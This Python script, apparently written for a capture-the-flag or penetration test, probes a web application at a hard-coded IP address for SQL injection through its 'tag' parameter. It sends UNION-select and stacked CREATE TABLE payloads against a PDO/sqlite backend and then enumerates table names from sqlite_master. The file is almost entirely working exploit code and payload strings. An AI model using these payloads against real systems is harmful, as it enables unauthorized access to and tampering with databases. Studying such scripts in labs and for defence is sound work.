# -*- coding: utf-8 -*-
"""Test stacked statements at the tag injection point (PDO->query on sqlite)."""
import sys, re, requests, urllib3
sys.path.insert(0, ".")
urllib3.disable_warnings()
from sq import scalar, union  # noqa
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}


def rawtag(tag):
    r = requests.get(BASE + "/", params={"tag": tag}, headers=UA, timeout=30)
    b = r.text
    err = ""
    m = re.search(r"(?:General error|Warning|Fatal error)[^<]{0,200}", b)
    if m:
        err = " ".join(m.group(0).split())
    rows = re.findall(r'<a href="/\?p=([^"]*)"', b)
    return len(rows), err


print("baseline union  :", rawtag("and 1=2 union select 1,2,3,4,5,6-- -"))
print("baseline benign :", rawtag("php"))

print()
print("=== stacked CREATE TABLE attempts")
payloads = [
    "and 1=2; create table zz1(a); -- -",
    "and 1=2;create table zz2(a)-- -",
    "and 1=2; create table zz3(a)",
    "x; create table zz4(a); -- -",
    "and 1=2 union select 1,2,3,4,5,6; create table zz5(a); -- -",
]
for p in payloads:
    print("%-58s -> %s" % (p[:58], rawtag(p)))

print()
print("=== check sqlite_master for created tables")
print(scalar("(select count(*) from sqlite_master)"))
for i in range(0, 10):
    print(i, scalar("(select hex(name) from sqlite_master limit 1 offset %d)" % i))
